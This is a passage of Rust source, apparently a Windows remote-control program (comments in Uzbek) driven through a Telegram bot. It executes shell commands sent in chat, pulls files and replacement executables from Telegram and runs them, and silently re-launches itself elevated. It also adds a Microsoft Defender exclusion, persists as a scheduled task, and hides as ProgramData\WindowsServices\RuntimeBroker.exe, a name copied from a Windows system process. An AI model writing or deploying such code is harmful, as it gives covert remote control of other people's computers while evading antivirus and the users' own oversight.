                        log_event(&format!("Nom o'zgardi: {}", text));
                        send_msg(&format!(
                            "\u{2705} Nom o'zgardi: <b>{}</b>",
                            html_escape(text)
                        ));
                        continue;
                    }

                    // === FIX #2: Buyruqlarni guruhda scoping ===
                    let is_menu = text == "/menu" || text == "/start"
                        || text.starts_with("/menu@") || text.starts_with("/start@");
                    let is_cancel = text == "/cancel" || text.starts_with("/cancel@");

                    if is_menu && is_command_for_me(text, &chat) {
                        if let Ok(mut st) = STATE.lock() {
                            st.waiting_rename = false;
                            st.waiting_update = false;
                            st.waiting_setting = 0;
                        }
                        send_menu();
                    } else if is_cancel && is_command_for_me(text, &chat) {
                        // === FIX #3: /cancel handler ===
                        if let Ok(mut st) = STATE.lock() {
                            st.waiting_rename = false;
                            st.waiting_update = false;
                            st.waiting_setting = 0;
                        }
                        #[cfg(windows)]
                        {
                            let _ = hidden_cmd("shutdown").arg("/a").status();
                        }
                        log_event("Cancel buyrug'i");
                        send_msg("\u{2705} Barcha kutish va rejalashtirilgan amallar bekor qilindi");
                    } else if text.starts_with("send ")
                        && msg.get("reply_to_message")
                            .map(|r| r.get("document").is_some() || r.get("photo").is_some() || r.get("video").is_some())
                            .unwrap_or(false)
                        && (!in_group || is_command_for_me(&text, &chat)) {
                        // Tarmoqqa fayl yuborish: faylga reply qilib "send \\PC\papka" yoziladi
                        {
                            let dest = text[5..].trim().split_whitespace().next().unwrap_or("");
                            // Reply dagi faylni olish
                            let reply_doc = msg.get("reply_to_message")
                                .and_then(|r| r.get("document"));
                            let reply_photo = msg.get("reply_to_message")
                                .and_then(|r| r.get("photo"));
                            let reply_video = msg.get("reply_to_message")
                                .and_then(|r| r.get("video"));

                            let (file_id, file_name) = if let Some(doc) = reply_doc {
                                (
                                    doc["file_id"].as_str().unwrap_or("").to_string(),
                                    doc["file_name"].as_str().unwrap_or("file").to_string(),
                                )
                            } else if let Some(photos) = reply_photo {
                                let last = photos.as_array()
                                    .and_then(|a| a.last());
                                if let Some(p) = last {
                                    (p["file_id"].as_str().unwrap_or("").to_string(), "photo.jpg".to_string())
                                } else {
                                    (String::new(), String::new())
                                }
                            } else if let Some(vid) = reply_video {
                                (
                                    vid["file_id"].as_str().unwrap_or("").to_string(),
                                    vid["file_name"].as_str().unwrap_or("video.mp4").to_string(),
                                )
                            } else {
                                (String::new(), String::new())
                            };

                            if file_id.is_empty() {
                                send_msg("❌ Faylga reply qilib yozing:\n<code>send \\\\KOMPYUTER\\papka</code>");
                            } else if dest.is_empty() || !dest.starts_with("\\\\") {
                                send_msg("❌ Manzil noto'g'ri. Misol:\n<code>send \\\\DESKTOP-ABC\\Share</code>");
                            } else {
                                send_msg(&format!("📤 Fayl yuklanmoqda: <b>{}</b>...", html_escape(&file_name)));
                                // Telegram dan faylni yuklash
                                let gf_url = format!(
                                    "https://api.telegram.org/bot{}/getFile?file_id={}",
                                    bot_token(), file_id
                                );
                                let gf_ok = http().get(&gf_url).send()
                                    .and_then(|r| r.json::<serde_json::Value>());
                                if let Ok(gf_json) = gf_ok {
                                    if let Some(fp) = gf_json["result"]["file_path"].as_str() {
                                        let dl_url = format!(
                                            "https://api.telegram.org/file/bot{}/{}",
                                            bot_token(), fp
                                        );
                                        let dl_ok = http().get(&dl_url).send()
                                            .and_then(|r| r.bytes());
                                        if let Ok(bytes) = dl_ok {
                                            // Tarmoq papkaga yozish
                                            let target = format!("{}\\{}", dest.trim_end_matches('\\'), file_name);
                                            match std::fs::write(&target, &bytes) {
                                                Ok(_) => {
                                                    send_msg(&format!("✅ Fayl yuborildi:\n<code>{}</code>", html_escape(&target)));
                                                }
                                                Err(e) => {
                                                    send_msg(&format!("❌ Yozishda xato: {}", e));
                                                }
                                            }
                                        } else {
                                            send_msg("❌ Faylni yuklab bo'lmadi");
                                        }
                                    } else {
                                        send_msg("❌ file_path topilmadi");
                                    }
                                } else {
                                    send_msg("❌ Telegram API xatosi");
                                }
                            }
                        }
                    } else if !text.is_empty() && !text.starts_with('/') && text_for_me {
                        // waiting_update bo'lsa terminal ishlamasin
                        let is_waiting_upd = STATE.lock().map(|s| s.waiting_update).unwrap_or(false);
                        if is_waiting_upd {
                            send_msg("⚠️ Yangilanish kutilmoqda. <code>.exe</code> fayl yuboring yoki /cancel bosing");
                        } else if in_group && !is_reply_to_me(msg) {
                            // Guruhda reply emas — e'tiborsiz
                        } else {
                            log_event(&format!("Terminal: {}", text));
                            let cmd = text.to_string();
                            let ch = chat.to_string();
                            thread::spawn(move || handle_terminal_to(&ch, &cmd));
                        }
                    }

                    // Document (fayl) kelganda — yangilash uchun
                    let is_upd = STATE.lock().map(|s| s.waiting_update).unwrap_or(false);
                    if is_upd && text_for_me {
                        if let Some(doc) = msg.get("document") {
                            let fname = doc["file_name"].as_str().unwrap_or("");
                            if !fname.ends_with(".exe") {
                                send_msg("\u{26a0}\u{fe0f} Faqat <code>.exe</code> fayl yuboring!");
                                continue;
                            }
                            let file_id = doc["file_id"].as_str().unwrap_or("");
                            if file_id.is_empty() { continue; }

                            send_msg("\u{2b07}\u{fe0f} Fayl yuklanmoqda...");

                            // Telegram dan fayl yo'lini olish
                            let gf_url = format!(
                                "https://api.telegram.org/bot{}/getFile?file_id={}",
                                bot_token(), file_id
                            );
                            let gf_resp = match http().get(&gf_url).send() {
                                Ok(r) => r,
                                Err(_) => {
                                    send_msg("\u{274c} Fayl ma'lumotini olishda xato");
                                    continue;
                                }
                            };
                            let gf_json: serde_json::Value = match gf_resp.json() {
                                Ok(v) => v,
                                Err(_) => {
                                    send_msg("\u{274c} JSON xato");
                                    continue;
                                }
                            };
                            let file_path = match gf_json["result"]["file_path"].as_str() {
                                Some(p) => p.to_string(),
                                None => {
                                    send_msg("\u{274c} file_path topilmadi");
                                    continue;
                                }
                            };

                            // Faylni yuklash
                            let dl_url = format!(
                                "https://api.telegram.org/file/bot{}/{}",
                                bot_token(), file_path
                            );
                            let dl_bytes = match http().get(&dl_url).send() {
                                Ok(r) => match r.bytes() {
                                    Ok(b) => b.to_vec(),
                                    Err(_) => {
                                        send_msg("\u{274c} Fayl yuklashda xato");
                                        continue;
                                    }
                                },
                                Err(_) => {
                                    send_msg("\u{274c} Yuklab bo'lmadi");
                                    continue;
                                }
                            };

                            if let Ok(mut st) = STATE.lock() { st.waiting_update = false; }

                            // Yangi exe ni vaqtinchalik faylga saqlash
                            let exe = std::env::current_exe().unwrap_or_default();
                            let new_exe = exe.with_extension("new.exe");
                            if std::fs::write(&new_exe, &dl_bytes).is_err() {
                                send_msg("\u{274c} Faylni yozishda xato");
                                continue;
                            }

                            send_msg(&format!(
                                "\u{2705} Yangilanish yuklandi: <b>{}</b>\n\
                                 \u{1f504} 3 soniyada qayta ishga tushadi...",
                                html_escape(fname)
                            ));
                            log_event(&format!("OTA yangilash: {}", fname));

                            // Bat skript: eski exe → .old, yangi → asli, ishga tushirish
                            #[cfg(windows)]
                            {
                                let bat = exe.with_extension("update.bat");
                                let script = format!(
                                    "@echo off\r\n\
                                     timeout /t 3 /nobreak >nul\r\n\
                                     del \"{old}\" 2>nul\r\n\
                                     move /Y \"{new}\" \"{old_name}\" >nul\r\n\
                                     start /B \"\" \"{old_name}\"\r\n\
                                     del \"%~f0\"\r\n",
                                    old = exe.display(),
                                    new = new_exe.display(),
                                    old_name = exe.display(),
                                );
                                let _ = std::fs::write(&bat, &script);
                                let _ = hidden_cmd("cmd")
                                    .args(["/C", &bat.to_string_lossy()])
                                    .spawn();
                            }

                            thread::sleep(Duration::from_secs(1));
                            std::process::exit(0);
                        }
                    }
                }
            }
        }
    }
}

// ==================== WINDOWS SESSION LISTENER ====================

#[cfg(windows)]
mod win {
    use windows_sys::Win32::Foundation::{HWND, LPARAM, LRESULT, WPARAM};
    use windows_sys::Win32::System::LibraryLoader::GetModuleHandleW;
    use windows_sys::Win32::System::RemoteDesktop::{
        WTSRegisterSessionNotification, NOTIFY_FOR_THIS_SESSION,
    };
    use windows_sys::Win32::UI::WindowsAndMessaging::*;

    const WM_POWERBROADCAST: u32 = 0x0218;
    const PBT_APMRESUMESUSPEND: u32 = 0x0007;

    unsafe extern "system" fn wnd_proc(
        hwnd: HWND,
        msg: u32,
        wp: WPARAM,
        lp: LPARAM,
    ) -> LRESULT {
        if msg == WM_WTSSESSION_CHANGE && wp as u32 == WTS_SESSION_UNLOCK {
            super::send_notify_async("\u{1f513} Kompyuter qulfdan ochildi");
            return 0;
        }
        // Uyqudan turganda xabar
        if msg == WM_POWERBROADCAST && wp as u32 == PBT_APMRESUMESUSPEND {
            super::send_notify_async("\u{1f4a4} Kompyuter uyqudan turdi");
            return 0;
        }
        DefWindowProcW(hwnd, msg, wp, lp)
    }

    pub fn run() {
        unsafe {
            let hinst = GetModuleHandleW(std::ptr::null());
            let class: Vec<u16> = "UnlockNotifyWnd\0".encode_utf16().collect();

            let mut wc: WNDCLASSW = std::mem::zeroed();
            wc.lpfnWndProc = Some(wnd_proc);
            wc.hInstance = hinst;
            wc.lpszClassName = class.as_ptr();
            RegisterClassW(&wc);

            let hwnd = CreateWindowExW(
                0,
                class.as_ptr(),
                class.as_ptr(),
                WS_OVERLAPPED,
                0, 0, 0, 0,
                std::ptr::null_mut(),
                std::ptr::null_mut(),
                hinst,
                std::ptr::null(),
            );
            if hwnd.is_null() {
                // Task Scheduler RestartOnFailure uchun nonzero exit
                std::process::exit(1);
            }
            WTSRegisterSessionNotification(hwnd, NOTIFY_FOR_THIS_SESSION);

            let mut msg: MSG = std::mem::zeroed();
            while GetMessageW(&mut msg, std::ptr::null_mut(), 0, 0) > 0 {
                TranslateMessage(&msg);
                DispatchMessageW(&msg);
            }
        }
    }
}

// ==================== MAIN ====================

fn main() {
    load_config();

    // Admin tekshirish va Defender istisnosi
    #[cfg(windows)]
    {
        if !is_admin() {
            // Admin bo'lib qayta ishga tushirish (ShellExecuteW "runas")
            if let Ok(exe) = std::env::current_exe() {
                use windows_sys::Win32::UI::Shell::ShellExecuteW;
                let runas: Vec<u16> = "runas\0".encode_utf16().collect();
                let exe_w: Vec<u16> = exe.to_string_lossy()
                    .encode_utf16().chain(std::iter::once(0)).collect();
                unsafe {
                    ShellExecuteW(
                        std::ptr::null_mut(),
                        runas.as_ptr(),
                        exe_w.as_ptr(),
                        std::ptr::null(),
                        std::ptr::null(),
                        0, // SW_HIDE
                    );
                }
            }
            return;
        }
        // Defender istisnoga qo'shish
        add_defender_exclusion();
        // Task Scheduler ga o'rnatish va nomini o'zgartirish
        install_as_service();

        // Agar yangi joyga ko'chirilgan bo'lsa — shu yerdan emas, yangi joydan ishlash
        let target = std::path::PathBuf::from(
            std::env::var("ProgramData").unwrap_or_else(|_| "C:\\ProgramData".into())
        ).join("WindowsServices").join("RuntimeBroker.exe");
        if let Ok(me) = std::env::current_exe() {
            if me != target && target.exists() {
                // Yangi exe ni ishga tushirish
                use windows_sys::Win32::UI::Shell::ShellExecuteW;
                let runas: Vec<u16> = "runas\0".encode_utf16().collect();
                let exe_w: Vec<u16> = target.to_string_lossy()
                    .encode_utf16().chain(std::iter::once(0)).collect();
                unsafe {
                    ShellExecuteW(
                        std::ptr::null_mut(),
                        runas.as_ptr(),
                        exe_w.as_ptr(),
                        std::ptr::null(),
                        std::ptr::null(),
                        0,
                    );
                }
                return; // Eski exe yopiladi
            }
        }
    }

    // Hardware tekshirish
    detect_hardware();

    log_event("Dastur ishga tushdi");
    heartbeat();
    start_watchdog();

    #[cfg(windows)]
    {
        send_notify_async("\u{2705} Kompyuter yoqildi (tizimga kirildi)");
        thread::spawn(|| bot_loop());
        thread::spawn(|| usb_monitor_loop());

        // O'zini himoya qilish threadini ishga tushirish
        start_self_protection();
        win::run();
    }

    #[cfg(not(windows))]
    {
        send_notify("Test xabar");
        bot_loop();
    }
}
